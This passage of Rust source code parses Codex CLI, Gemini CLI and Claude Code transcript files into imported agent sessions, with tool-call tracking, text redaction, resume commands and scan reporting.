            .get("timestamp")
            .or_else(|| inner.get("timestamp"))
            .and_then(Value::as_str)
            .map(ToString::to_string)
            .or_else(|| session_start.clone());

        // Capture Codex `response_item` tool calls (`function_call`, `custom_tool_call`, `local_shell_call`, `web_search_call`)
        let inner_type = inner.get("type").and_then(Value::as_str).unwrap_or("");
        match inner_type {
            "function_call" | "custom_tool_call" => {
                let name = inner
                    .get("name")
                    .and_then(Value::as_str)
                    .unwrap_or("tool")
                    .to_string();
                if name.contains("subagent") || name == "spawn_agent" {
                    subagent_count += 1;
                }
                pending_tools.push(name);
                if let Some(args) = inner.get("arguments").or_else(|| inner.get("input")) {
                    extract_tool_paths_from_json(args, &mut touched_files);
                }
                continue;
            }
            "local_shell_call" => {
                pending_tools.push("shell".to_string());
                if let Some(act) = inner.get("action") {
                    extract_tool_paths_from_json(act, &mut touched_files);
                }
                continue;
            }
            "web_search_call" => {
                pending_tools.push("web_search".to_string());
                continue;
            }
            "file_search_call" => {
                pending_tools.push("file_search".to_string());
                continue;
            }
            _ => {}
        }

        // Capture Codex `event_msg` (`user_message` / `agent_message`) as fallback when a stream
        // interrupted before `response_item` flushed or on event-only CLI builds.
        if outer_type == "event_msg" {
            let ev_role = match inner_type {
                "user_message" => Some("user"),
                "agent_message" => Some("assistant"),
                _ => None,
            };
            if let Some(r) = ev_role {
                if let Some(msg_txt) = inner
                    .get("message")
                    .or_else(|| inner.get("text"))
                    .and_then(Value::as_str)
                {
                    let red = redact_sensitive_text(msg_txt);
                    let cleaned = red.trim();
                    if !cleaned.is_empty() && !is_codex_boilerplate(cleaned) {
                        // Coalesce consecutive identical event_msg notifications
                        let dup_last = event_turns
                            .last()
                            .is_some_and(|prev| prev.role == r && prev.content == cleaned);
                        if !dup_last {
                            event_turns.push(ImportedTurn {
                                role: r.to_string(),
                                content: cleaned.to_string(),
                                model_hint: current_model.clone(),
                                tool_actions: Vec::new(),
                                timestamp: line_ts,
                                key: None,
                            });
                        }
                    }
                }
            }
            continue;
        }

        let role = inner
            .get("role")
            .or_else(|| val.get("role"))
            .or_else(|| val.get("author"))
            .and_then(Value::as_str)
            .unwrap_or("");
        let mapped_role = match role {
            "user" | "human" => Some("user"),
            "assistant" | "model" | "agent" => Some("assistant"),
            _ => None,
        };

        if let Some(r) = mapped_role {
            let mut text = inner
                .get("content")
                .or_else(|| val.get("content"))
                .or_else(|| val.get("text"))
                .and_then(Value::as_str)
                .map(redact_sensitive_text)
                .unwrap_or_default();

            let mut key_of_whole = None;
            if text.is_empty() {
                if let Some(arr) = inner
                    .get("content")
                    .or_else(|| val.get("parts"))
                    .or_else(|| val.get("content"))
                    .and_then(Value::as_array)
                {
                    let collected: Vec<String> = arr
                        .iter()
                        .filter(|p| {
                            !matches!(
                                p.get("type").and_then(Value::as_str),
                                Some("reasoning" | "thinking" | "tool_result")
                            )
                        })
                        .filter_map(|p| p.get("text").and_then(Value::as_str))
                        .map(redact_sensitive_text)
                        .collect();
                    text = collected.join("\n");
                    let words = collected.iter().filter(|p| !is_codex_picture_tag(p));
                    let words: Vec<&str> = words.map(String::as_str).collect();
                    if source == ExternalAgentSource::CodexCli && words.len() < collected.len() {
                        // The chats have it under the key of the text with the tags.
                        key_of_whole = Some(key_of_text(r, text.trim(), &mut with_pictures));
                        text = words.join("\n");
                        if text.trim().is_empty() {
                            text = ATTACHMENTS[0].to_string();
                        }
                    }
                }
            }

            let mut tool_actions = if r == "assistant" {
                std::mem::take(&mut pending_tools)
            } else {
                pending_tools.clear();
                Vec::new()
            };
            if let Some(tool) = val.get("tool_name").and_then(Value::as_str) {
                if tool == "invoke_subagent" {
                    subagent_count += 1;
                }
                tool_actions.push(tool.to_string());
            }
            if let Some(fp) = val.get("target_file").and_then(Value::as_str) {
                touched_files.insert(fp.to_string());
            }

            let cleaned = text.trim();
            let is_context = source == ExternalAgentSource::GeminiCli && is_gemini_context(cleaned);
            if !cleaned.is_empty() && !is_codex_boilerplate(cleaned) && !is_context {
                // What an event says up to here is in the items.
                event_turns.clear();
                let item_key = inner
                    .get("id")
                    .or_else(|| val.get("uuid"))
                    .and_then(Value::as_str)
                    .filter(|s| !s.is_empty())
                    .map(|id| format!("{}:{id}", source.as_str()))
                    .or(key_of_whole);
                turns.push(ImportedTurn {
                    role: r.to_string(),
                    content: cleaned.to_string(),
                    model_hint: inner
                        .get("model")
                        .or_else(|| val.get("model"))
                        .and_then(Value::as_str)
                        .map(ToString::to_string)
                        .or_else(|| (r == "assistant").then(|| current_model.clone()).flatten()),
                    tool_actions: dedup_keep_order(tool_actions),
                    timestamp: line_ts,
                    key: item_key,
                });
            }
        }
    }

    if turns.is_empty() && !event_turns.is_empty() {
        turns = event_turns;
    } else if !event_turns.is_empty() {
        // Recover any trailing interrupted `event_msg` turns not yet committed as `response_item`.
        event_turns.retain(|event| !has_codex_event(&turns, event));
        turns.extend(event_turns);
    }

    if !pending_tools.is_empty() && !turns.is_empty() {
        let tools = dedup_keep_order(pending_tools);
        if let Some(last_asst) = turns.iter_mut().rev().find(|t| t.role == "assistant") {
            let mut merged = std::mem::take(&mut last_asst.tool_actions);
            merged.extend(tools);
            last_asst.tool_actions = dedup_keep_order(merged);
        } else {
            turns.push(ImportedTurn {
                role: "assistant".to_string(),
                content: format!("Tools run: {}", tools.join(", ")),
                model_hint: current_model,
                tool_actions: tools,
                timestamp: session_start,
                key: None,
            });
        }
    }

    if turns.is_empty() {
        return Ok(None);
    }
    if matches!(
        source,
        ExternalAgentSource::CodexCli | ExternalAgentSource::GeminiCli
    ) && turns
        .iter()
        .find(|t| t.role == "user")
        .is_some_and(|t| is_mirk_run(&t.content))
    {
        return Ok(None);
    }

    let title = turns
        .iter()
        // A picture alone says nothing about the chat.
        .find(|t| t.role == "user" && !ATTACHMENTS.contains(&t.content.as_str()))
        .map(|t| title_from_text(&t.content))
        .filter(|t| !t.is_empty())
        .unwrap_or_else(|| format!("{} session", source.display_name()));

    let resume_cmd = match source {
        _ if !is_safe_resume_id(&session_id) => None,
        ExternalAgentSource::CodexCli => Some(format!("codex resume {session_id}")),
        ExternalAgentSource::ClaudeCode => Some(format!("claude --resume {session_id}")),
        ExternalAgentSource::GeminiCli => Some(format!("gemini --resume {session_id}")),
        _ => None,
    };

    Ok(Some(ImportedAgentSession {
        source,
        external_session_id: session_id,
        folder,
        working_dir,
        title,
        resume_cmd,
        subagent_count,
        touched_files: touched_files.into_iter().collect(),
        turns,
        transcript_path: path.to_string_lossy().to_string(),
        bad_lines,
        remote: remote == Some(true),
        remote_ids: Vec::new(),
    }))
}

/// Loads `~/.gemini/projects.json` (`{"projects": {"/abs/path": "slug"}}`) into `slug -> /abs/path`.
fn load_gemini_projects_map(gemini_home: &Path) -> HashMap<String, String> {
    let mut map = HashMap::new();
    let p = gemini_home.join("projects.json");
    let Ok(raw) = std::fs::read_to_string(p) else {
        return map;
    };
    let Ok(val) = serde_json::from_str::<Value>(&raw) else {
        return map;
    };
    if let Some(obj) = val.get("projects").and_then(Value::as_object) {
        for (abs_path, slug_val) in obj {
            if let Some(slug) = slug_val.as_str().map(str::trim).filter(|s| !s.is_empty()) {
                if !abs_path.trim().is_empty() {
                    map.insert(slug.to_string(), abs_path.trim().to_string());
                }
            }
        }
    }
    map
}

/// Resolves `(folder, working_dir)` for a Gemini CLI transcript under `<tmp>/<slug>/chats/session-*`
/// by checking `<tmp>/<slug>/.project_root` first and `~/.gemini/projects.json` second.
fn resolve_gemini_project_context(
    transcript_path: &Path,
    projects_map: Option<&HashMap<String, String>>,
) -> (String, Option<String>) {
    // Walk up 1..=2 directories (`chats/` -> `<slug>/`) looking for `.project_root`.
    let mut cur = transcript_path.parent();
    for _ in 0..2 {
        let Some(dir) = cur else { break };
        let marker = dir.join(".project_root");
        if let Ok(root_raw) = std::fs::read_to_string(&marker) {
            let root = root_raw.trim();
            if !root.is_empty() {
                let folder = last_path_segment(root).unwrap_or_else(|| GEMINI_FOLDER.to_string());
                return (folder, Some(root.to_string()));
            }
        }
        if let Some(slug) = dir.file_name().and_then(|s| s.to_str()) {
            if let Some(abs) = projects_map.and_then(|m| m.get(slug)) {
                let folder = last_path_segment(abs).unwrap_or_else(|| GEMINI_FOLDER.to_string());
                return (folder, Some(abs.clone()));
            }
        }
        cur = dir.parent();
    }
    (GEMINI_FOLDER.to_string(), None)
}

fn gemini_messages_to_turns(
    msgs: &[Value],
    session_start: &Option<String>,
    touched_files: &mut BTreeSet<String>,
) -> Vec<ImportedTurn> {
    let mut turns = Vec::new();
    let mut pending_tools: Vec<String> = Vec::new();
    let mut pending_model: Option<String> = None;

    for m in msgs {
        let kind = m
            .get("type")
            .or_else(|| m.get("role"))
            .and_then(Value::as_str)
            .unwrap_or("");
        let role = match kind {
            "user" | "human" => "user",
            "gemini" | "assistant" | "model" => "assistant",
            _ => continue,
        };
        let content = m
            .get("content")
            .and_then(|c| {
                c.as_str().map(ToString::to_string).or_else(|| {
                    c.as_array().map(|arr| {
                        arr.iter()
                            .filter_map(|p| {
                                p.as_str().or_else(|| p.get("text").and_then(Value::as_str))
                            })
                            .collect::<Vec<_>>()
                            .join("\n")
                    })
                })
            })
            .unwrap_or_default();

        let mut tool_actions: Vec<String> = Vec::new();
        if let Some(calls) = m.get("toolCalls").and_then(Value::as_array) {
            for call in calls {
                if let Some(name) = call
                    .get("name")
                    .or_else(|| call.get("displayName"))
                    .and_then(Value::as_str)
                {
                    tool_actions.push(name.to_string());
                }
                if let Some(args) = call.get("args").or_else(|| call.get("input")) {
                    extract_tool_paths_from_json(args, touched_files);
                }
            }
        }

        let model_hint = m
            .get("model")
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
            .map(ToString::to_string);

        if is_gemini_context(&content) {
            continue;
        }
        if content.trim().is_empty() {
            if role == "assistant" {
                pending_tools.append(&mut tool_actions);
                if pending_model.is_none() {
                    pending_model = model_hint;
                }
            }
            continue;
        }
        if role == "assistant" {
            let mut all = std::mem::take(&mut pending_tools);
            all.append(&mut tool_actions);
            tool_actions = dedup_keep_order(all);
        } else {
            pending_tools.clear();
            pending_model = None;
        }
        turns.push(ImportedTurn {
            role: role.to_string(),
            content: redact_sensitive_text(content.trim()),
            model_hint: model_hint.or_else(|| pending_model.take()),
            tool_actions,
            timestamp: m
                .get("timestamp")
                .and_then(Value::as_str)
                .map(ToString::to_string)
                .or_else(|| session_start.clone()),
            key: m
                .get("id")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(|id| format!("gm:{id}")),
        });
    }

    if !pending_tools.is_empty() {
        let tools = dedup_keep_order(pending_tools);
        turns.push(ImportedTurn {
            role: "assistant".to_string(),
            content: format!("Tools run: {}", tools.join(", ")),
            model_hint: pending_model,
            tool_actions: tools,
            timestamp: session_start.clone(),
            key: None,
        });
    }

    turns
}

/// Parses a Gemini CLI v0.45–v0.65+ append-only `.jsonl` transcript (`ChatRecordingService` format),
/// replaying in-place message `id` updates, `$set`/`$patch` metadata updates, and `$rewindTo` rewinds,
/// while filtering out `kind == "subagent"` internal transcripts.
pub fn parse_gemini_cli_jsonl_file(path: &Path) -> Result<Option<ImportedAgentSession>> {
    let raw = read_transcript_lossy(path)
        .with_context(|| format!("Failed reading Gemini CLI JSONL transcript {:?}", path))?;
    parse_gemini_cli_jsonl_str(path, &raw, None, true)
}

fn parse_gemini_cli_jsonl_str(
    path: &Path,
    raw: &str,
    projects_map: Option<&HashMap<String, String>>,
    from_disk: bool,
) -> Result<Option<ImportedAgentSession>> {
    let mut bad_lines = 0usize;
    let mut session_id: Option<String> = None;
    let mut session_start: Option<String> = None;
    let mut summary_title: Option<String> = None;
    let mut saw_gemini_schema = false;

    // Ordered message timeline supporting O(1) in-place updates when Gemini CLI re-appends an `id`
    // and clean suffix truncation on `{"$rewindTo": "<messageId>"}`.
    let mut ordered_ids: Vec<String> = Vec::new();
    let mut msg_by_id: HashMap<String, Value> = HashMap::new();
    let mut anon_counter = 0usize;

    for line in raw.lines().filter(|l| !l.trim().is_empty()) {
        let Ok(val) = serde_json::from_str::<Value>(line) else {
            bad_lines += 1;
            continue;
        };

        // 1. Rewind operation: `{"$rewindTo": "<messageId>"}` removes `<messageId>` and all later messages.
        if let Some(rewind_id) = val.get("$rewindTo").and_then(Value::as_str) {
            saw_gemini_schema = true;
            if let Some(pos) = ordered_ids.iter().position(|id| id == rewind_id) {
                for removed in ordered_ids.drain(pos..) {
                    msg_by_id.remove(&removed);
                }
            }
            continue;
        }

        // 2. Metadata patch operations: `{"$set": {...}}` / `{"$patch": {...}}`
        if let Some(set_obj) = val.get("$set").or_else(|| val.get("$patch")) {
            saw_gemini_schema = true;
            if let Some(s) = set_obj
                .get("summary")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                summary_title = Some(s.chars().take(80).collect());
            }
            continue;
        }

        // 3. Header / metadata fields (`sessionId`, `projectHash`, `startTime`, `kind`, `summary`)
        if let Some(kind) = val.get("kind").and_then(Value::as_str) {
            saw_gemini_schema = true;
            if kind == "subagent" {
                return Ok(None);
            }
        }
        if val.get("projectHash").is_some() {
            saw_gemini_schema = true;
        }
        if let Some(sid) = val
            .get("sessionId")
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
        {
            if session_id.is_none() {
                session_id = Some(sid.to_string());
            }
        }
        if session_start.is_none() {
            session_start = val
                .get("startTime")
                .and_then(Value::as_str)
                .map(ToString::to_string);
        }
        if let Some(s) = val
            .get("summary")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            summary_title = Some(s.chars().take(80).collect());
        }

        // 4. Message record (`type: "user" | "gemini" | "info" | ...`)
        if let Some(rec_type) = val.get("type").and_then(Value::as_str) {
            if matches!(rec_type, "user" | "gemini" | "info" | "warning" | "error") {
                if rec_type == "gemini" || val.get("toolCalls").is_some() {
                    saw_gemini_schema = true;
                }
                let id = val
                    .get("id")
                    .and_then(Value::as_str)
                    .filter(|s| !s.is_empty())
                    .map(ToString::to_string)
                    .unwrap_or_else(|| {
                        anon_counter += 1;
                        format!("__anon_{anon_counter}")
                    });
                if !msg_by_id.contains_key(&id) {
                    ordered_ids.push(id.clone());
                }
                msg_by_id.insert(id, val);
            }
        }
    }

    if !saw_gemini_schema && msg_by_id.is_empty() {
        return Ok(None);
    }

    let timeline: Vec<Value> = ordered_ids
        .into_iter()
        .filter_map(|id| msg_by_id.remove(&id))
        .collect();
    let mut touched_files = BTreeSet::new();
    let turns = gemini_messages_to_turns(&timeline, &session_start, &mut touched_files);
    if turns.is_empty() {
        return Ok(None);
    }
    if turns
        .iter()
        .find(|t| t.role == "user")
        .is_some_and(|t| is_mirk_run(&t.content))
    {
        return Ok(None);
    }

    let sid = session_id
        .or_else(|| {
            path.file_stem()
                .and_then(|s| s.to_str())
                .map(ToString::to_string)
        })
        .unwrap_or_else(|| "gemini-session".to_string());
    let (folder, working_dir) = if from_disk {
        resolve_gemini_project_context(path, projects_map)
    } else {
        (GEMINI_FOLDER.to_string(), None)
    };
    let title = summary_title
        .or_else(|| {
            turns
                .iter()
                .find(|t| t.role == "user")
                .map(|t| title_from_text(&t.content))
                .filter(|t| !t.is_empty())
        })
        .unwrap_or_else(|| "Gemini CLI session".to_string());
    let resume_cmd = is_safe_resume_id(&sid).then(|| format!("gemini --resume {sid}"));

    Ok(Some(ImportedAgentSession {
        source: ExternalAgentSource::GeminiCli,
        external_session_id: sid,
        folder,
        working_dir,
        title,
        resume_cmd,
        subagent_count: 0,
        touched_files: touched_files.into_iter().collect(),
        turns,
        transcript_path: path.to_string_lossy().to_string(),
        bad_lines,
        remote: false,
        remote_ids: Vec::new(),
    }))
}

fn parse_gemini_cli_json_file_with_map(
    path: &Path,
    projects_map: Option<&HashMap<String, String>>,
) -> Option<ImportedAgentSession> {
    let raw = read_transcript_lossy(path).ok()?;
    let val: Value = serde_json::from_str(&raw).ok()?;
    if val.get("kind").and_then(Value::as_str) == Some("subagent") {
        return None;
    }
    let msgs = val.get("messages")?.as_array()?;
    let session_start = val
        .get("startTime")
        .and_then(Value::as_str)
        .map(ToString::to_string);
    let mut touched_files = BTreeSet::new();
    let turns = gemini_messages_to_turns(msgs, &session_start, &mut touched_files);
    if turns.is_empty() {
        return None;
    }
    if turns
        .iter()
        .find(|t| t.role == "user")
        .is_some_and(|t| is_mirk_run(&t.content))
    {
        return None;
    }
    let session_id = val
        .get("sessionId")
        .and_then(Value::as_str)
        .map(ToString::to_string)
        .or_else(|| {
            path.file_stem()
                .and_then(|s| s.to_str())
                .map(ToString::to_string)
        })
        .unwrap_or_else(|| "gemini-session".to_string());
    let summary = val
        .get("summary")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(|s| s.chars().take(80).collect::<String>());
    let title = summary
        .or_else(|| {
            turns
                .iter()
                .find(|t| t.role == "user")
                .map(|t| title_from_text(&t.content))
                .filter(|t| !t.is_empty())
        })
        .unwrap_or_else(|| "Gemini CLI session".to_string());
    let (folder, working_dir) = resolve_gemini_project_context(path, projects_map);
    let resume_cmd =
        is_safe_resume_id(&session_id).then(|| format!("gemini --resume {session_id}"));
    Some(ImportedAgentSession {
        source: ExternalAgentSource::GeminiCli,
        external_session_id: session_id,
        folder,
        working_dir,
        title,
        resume_cmd,
        subagent_count: 0,
        touched_files: touched_files.into_iter().collect(),
        turns,
        transcript_path: path.to_string_lossy().to_string(),
        bad_lines: 0,
        remote: false,
        remote_ids: Vec::new(),
    })
}

#[cfg(test)]
fn parse_gemini_cli_json_file(path: &Path) -> Option<ImportedAgentSession> {
    parse_gemini_cli_json_file_with_map(path, None)
}

/// Default folder label when a Gemini CLI transcript has no `.project_root` or `projects.json` entry.
const GEMINI_FOLDER: &str = "Gemini CLI";

/// Counters describing one scan, so the UI can say what was (not) imported instead of silently
/// dropping files.
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
pub struct ScanReport {
    /// Transcript files considered after filtering sub-agent / duplicate files.
    pub scanned_files: usize,
    /// Sub-agent and `transcript_full` files that were filtered out (not conversations).
    pub skipped_subagent_files: usize,
    /// Files that could not be read or contained no conversation.
    pub unreadable_or_empty_files: usize,
    /// Malformed JSON lines skipped inside parsed transcripts.
    pub bad_lines: usize,
    /// Files left out because of the per-root limit (the OLDEST ones, by modification time).
    pub truncated_by_limit: usize,
    /// Where each history source was looked for and what was found there.
    #[serde(default)]
    pub sources: Vec<SourceScan>,
    #[serde(skip)]
    pub apps: AppNotes,
}

/// What the tools' own apps note about their chats.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct AppNotes {
    pub sessions: Vec<AppSession>,
    /// Some of the notes could not be read.
    pub is_partial: bool,
}

/// A session as the app of its tool knows it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AppSession {
    pub id: String,
    pub archived: bool,
    pub part_of: Option<AppPart>,
}

/// The session of the chat that another session belongs to.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum AppPart {
    /// It began as a copy of that one.
    Branch(String),
    /// The app went on in that one.
    Earlier(String),
}

/// One history location checked during a scan (shown in the Sync panel).
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
pub struct SourceScan {
    /// `claude_code`, `codex_cli`, ...
    pub source: String,
    /// Human name ("Claude Code").
    pub label: String,
    /// The folder that was checked.
    pub path: String,
    /// The folder exists.
    pub found: bool,
    /// Conversations read from it in this scan.
    pub sessions: usize,
}

impl ScanReport {
    pub fn merge(&mut self, other: &ScanReport) {
        self.scanned_files += other.scanned_files;
        self.skipped_subagent_files += other.skipped_subagent_files;
        self.unreadable_or_empty_files += other.unreadable_or_empty_files;
        self.bad_lines += other.bad_lines;
        self.truncated_by_limit += other.truncated_by_limit;
        self.sources.extend(other.sources.iter().cloned());
        self.apps
            .sessions
            .extend(other.apps.sessions.iter().cloned());
        self.apps.is_partial |= other.apps.is_partial;
    }

    /// Records one checked location; repeated locations of a source are summed.
    pub fn note_source(
        &mut self,
        src: ExternalAgentSource,
        path: &Path,
        found: bool,
        sessions: usize,
    ) {
        let mut path = path.to_string_lossy().to_string();
        if cfg!(windows) && !path.contains("://") {
            // Roots are built with `join("a/b")`; show one separator style (`C:\x/y` looks broken).
            // Cloud sources (`jules://sessions`) are addresses, not folders.
            path = path.replace('/', "\\");
        }
        if let Some(e) = self
            .sources
            .iter_mut()
            .find(|e| e.source == src.as_str() && e.path == path)
        {
            e.found |= found;
            e.sessions += sessions;
            return;
        }
        self.sources.push(SourceScan {
            source: src.as_str().to_string(),
            label: src.display_name().to_string(),
            path,
            found,
            sessions,
        });
    }
}

/// Default cap of transcript files per scanned root (newest first). Override with
/// `MIRK_IMPORT_MAX_FILES`.
pub const DEFAULT_MAX_FILES_PER_ROOT: usize = 2000;

fn max_files_per_root() -> usize {
    std::env::var("MIRK_IMPORT_MAX_FILES")
        .ok()
        .and_then(|v| v.trim().parse::<usize>().ok())
        .filter(|n| *n > 0)
        .unwrap_or(DEFAULT_MAX_FILES_PER_ROOT)
}

fn file_mtime(path: &Path) -> std::time::SystemTime {
    std::fs::metadata(path)
        .and_then(|m| m.modified())
        .unwrap_or(std::time::UNIX_EPOCH)
}

/// Newest first; ties broken by path so the order is deterministic.
fn sort_newest_first(files: &mut [(PathBuf, std::time::SystemTime)]) {
    files.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));
}

fn mtime_rfc3339(t: std::time::SystemTime) -> Option<String> {
    (t != std::time::UNIX_EPOCH).then(|| chrono::DateTime::<chrono::Utc>::from(t).to_rfc3339())
}

/// Normalises a transcript timestamp to UTC RFC 3339 (lexicographically sortable); `None` when it
/// does not parse.
pub fn normalize_timestamp(ts: &str) -> Option<String> {
    chrono::DateTime::parse_from_rfc3339(ts.trim())
        .ok()
        .map(|d| d.with_timezone(&chrono::Utc).to_rfc3339())
}

/// The key of a message that has none of its own: `h:<hash>:<n>`, `n` counting identical ones.
fn key_of_text(role: &str, content: &str, seen: &mut HashMap<String, usize>) -> String {
    let hash = sha2::Sha256::digest(format!("{role}\n{content}").as_bytes());
    let hash = hex::encode(hash)[..20].to_string();
    let n = seen.entry(hash.clone()).or_insert(0);
    *n += 1;
    format!("h:{hash}:{}", *n - 1)
}

impl ImportedAgentSession {
    /// Collision-free thread id: derived from the FULL source + session id (never a truncated
    /// prefix, which made distinct sessions with a common prefix overwrite each other).
    pub fn stable_thread_id(&self) -> String {
        let digest = sha2::Sha256::digest(
            format!("{}:{}", self.source.as_str(), self.external_session_id).as_bytes(),
        );
        format!("th-ext-{}", &hex::encode(digest)[..24])
    }

    /// Gives every turn without a source key a content-derived one, so re-importing the same
    /// transcript never duplicates messages.
    pub fn assign_missing_keys(&mut self) {
        let mut seen: HashMap<String, usize> = HashMap::new();
        for t in &mut self.turns {
            if t.key.is_none() {
                t.key = Some(key_of_text(&t.role, &t.content, &mut seen));
            }
        }
    }

    /// Notes the folder the session works in, if it is known and the transcript did not say it.
    fn use_folder(&mut self, dir: Option<String>) {
        if let Some(dir) = dir.filter(|_| self.working_dir.is_none()) {
            if let Some(name) = last_path_segment(&dir) {
                self.folder = name;
            }
            self.working_dir = Some(dir);
        }
    }

    /// Fills turns lacking a timestamp (Gemini/Cursor/old Codex files) with the file's
    /// modification time, so a session sorts by when it was last active rather than imported.
    fn fill_missing_timestamps(&mut self, fallback: Option<&str>) {
        let Some(fb) = fallback else { return };
        for t in &mut self.turns {
            if t.timestamp
                .as_deref()
                .and_then(normalize_timestamp)
                .is_none()
            {
                t.timestamp = Some(fb.to_string());
            }
        }
    }
}

/// A transcript file as one scan saw it.
#[derive(Debug, Clone)]
struct TranscriptFile {
    path: PathBuf,
    /// Taken BEFORE reading: a file that grows meanwhile no longer matches it and is read again
    /// by a later scan. `None` when the file could not be looked at.
    stamp: Option<FileStamp>,
    parser: TranscriptParser,
    context: String,
    /// Given to turns without a time / a model of their own. The time of the file if there is none.
    fallback_time: Option<String>,
    fallback_model: Option<String>,
    gemini_projects: Option<Arc<HashMap<String, String>>>,
}

impl TranscriptFile {
    fn new(path: PathBuf, parser: TranscriptParser, context: String) -> Self {
        let mut file = Self {
            path,
            stamp: None,
            parser,
            context,
            fallback_time: None,
            fallback_model: None,
            gemini_projects: None,
        };
        file.look();
        file
    }

    /// Notes the size and time that the file has now.
    fn look(&mut self) {
        let file = std::fs::metadata(&self.path).ok();
        self.stamp = file.and_then(|m| {
            Some(FileStamp {
                mtime: m.modified().ok()?,
                len: m.len(),
                parser: self.parser,
                context: self.context.clone(),
            })
        });
    }

    fn is_long(&self) -> bool {
        // Only for Claude Code the size of the file does not matter. The others are refused at once
        // when they are too large, which is no work.
        let is_claude = self.parser == TranscriptParser::Jsonl(ExternalAgentSource::ClaudeCode);
        let is_long =
            |len| len >= LONG_TRANSCRIPT && (is_claude || len <= MAX_TRANSCRIPT_BYTES as u64);
        self.stamp.as_ref().is_some_and(|s| is_long(s.len))
    }

    /// The session's id as far as the name of the file tells it, or an empty text.
    fn id_by_name(&self) -> String {
        if self.parser == TranscriptParser::Jsonl(ExternalAgentSource::Antigravity) {
            let id = antigravity_chat_id(&self.path);
            return id.unwrap_or_default().to_string();
        }
        id_in_name(&self.path).unwrap_or_default().to_string()
    }

    /// What can be said about the session without opening the file.
    fn unread_session(&self) -> ImportedAgentSession {
        let source = match self.parser {
            TranscriptParser::Jsonl(source) => source,
            TranscriptParser::CoworkAudit => ExternalAgentSource::ClaudeApp,
        };
        ImportedAgentSession {
            source,
            external_session_id: self.id_by_name(),
            folder: String::new(),
            working_dir: None,
            title: String::new(),
            resume_cmd: None,
            subagent_count: 0,
            touched_files: Vec::new(),
            turns: Vec::new(),
            transcript_path: self.path.to_string_lossy().to_string(),
            bad_lines: 0,
            remote: false,
            remote_ids: Vec::new(),
        }
    }

    /// Reads and parses the whole file. `Ok(None)`: it holds no conversation.
    fn read(&self) -> Result<Option<ImportedAgentSession>> {
        let path = &self.path;
        let parsed = match self.parser {
            TranscriptParser::Jsonl(ExternalAgentSource::ClaudeCode) => {
                parse_claude_code_jsonl_file(path)?
            }
            TranscriptParser::Jsonl(src) => {
                let raw = read_transcript_lossy(path)
                    .with_context(|| format!("Failed reading {src:?} transcript {path:?}"))?;
                let gemini = if src == ExternalAgentSource::GeminiCli {
                    let projects = self.gemini_projects.as_deref();
                    parse_gemini_cli_jsonl_str(path, &raw, projects, true)
                        .ok()
                        .flatten()
                } else {
                    None
                };
                match gemini {
                    Some(sess) => Some(sess),
                    None => {
                        let folder = default_folder_for(src);
                        parse_generic_agent_jsonl_from(path, &raw, src, folder, true)?
                    }
                }
            }
            TranscriptParser::CoworkAudit => {
                let turns = parse_claude_cowork_audit_jsonl(path)
                    .with_context(|| format!("no conversation in {path:?}"))?;
                Some(ImportedAgentSession {
                    source: ExternalAgentSource::ClaudeApp,
                    external_session_id: String::new(),
                    folder: String::new(),
                    working_dir: None,
                    title: turns
                        .iter()
                        .find(|t| t.role == "user")
                        .map(|t| title_from_text(&t.content))
                        .unwrap_or_else(|| "Claude Desktop session".to_string()),
                    resume_cmd: None,
                    subagent_count: 0,
                    touched_files: Vec::new(),
                    turns,
                    transcript_path: path.to_string_lossy().to_string(),
                    bad_lines: 0,
                    remote: false,
                    remote_ids: Vec::new(),
                })
            }
        };
        if gentle_reading::is_stopped() {
            anyhow::bail!("the reading was broken off, so a part may be missing");
        }
        let time_of_file = || mtime_rfc3339(self.stamp.as_ref()?.mtime);
        let fallback_time = self.fallback_time.clone().or_else(time_of_file);
        Ok(parsed.map(|mut sess| {
            if let Some(model) = &self.fallback_model {
                for turn in &mut sess.turns {
                    if turn.role == "assistant" && turn.model_hint.is_none() {
                        turn.model_hint = Some(model.clone());
                    }
                }
            }
            sess.fill_missing_timestamps(fallback_time.as_deref());
            sess
        }))
    }

    /// For a scan: a conversation that was read almost to its end and is too large counts as none,
    /// because the next scan would do all that work again.
    fn read_once(&self) -> Result<Result<ImportedAgentSession, NoSession>> {
        match self.read() {
            Ok(session) => Ok(session.ok_or(NoSession::Empty)),
            Err(err) if err.is::<TooLarge>() => Ok(Err(NoSession::Empty)),
            Err(err) if err.is::<SubagentTranscript>() => Ok(Err(NoSession::Subagent)),
            Err(err) => Err(err),
        }
    }
}

/// A conversation that a scan found, as far as it is known without reading it.
pub struct FoundSession {
    /// Without its messages, unless it does not come from a transcript.
    session: ImportedAgentSession,
    stored: Option<StoredAs>,
    /// See [`KnownTranscript::title`].
    title: Option<String>,
    is_new: bool,
    is_long: bool,
}

impl std::ops::Deref for FoundSession {
    type Target = ImportedAgentSession;
    fn deref(&self) -> &ImportedAgentSession {
        &self.session
    }
}

impl FoundSession {
    /// Never read, or changed since then. All that is sure is the source; the id can be empty.
    pub fn is_new(&self) -> bool {
        self.is_new
    }

    /// Reading it is a lot of work.
    pub fn is_long(&self) -> bool {
        self.is_long
    }

    /// The mark that [`SessionSink::store`] gave, when nothing changed since then.
    pub fn stored_mark(&self) -> Option<u64> {
        let stored = self.stored.as_ref()?;
        stored
            .is_as(&self.session, self.title.as_ref())
            .then_some(stored.mark)
            .flatten()
    }
}

/// Takes the conversations that a scan finds, one at a time: they can be gigabytes together.
pub trait SessionSink {
    /// Whether the messages are needed. Asked before the transcript is opened.
    fn needs(&mut self, found: &FoundSession) -> bool;

    /// `None`: it could not be stored. Otherwise the mark of what is stored now, if there is one.
    fn store(&mut self, session: ImportedAgentSession) -> Option<Option<u64>>;

    /// The transcript itself says that this session is that of a helper, no conversation with a
    /// person. An earlier Mirk may have stored it as one.
    fn is_helper(&mut self, _source: ExternalAgentSource, _id: &str) {}

    /// Whether there is something stored of this session. Then [`Self::has_end`] is asked too.
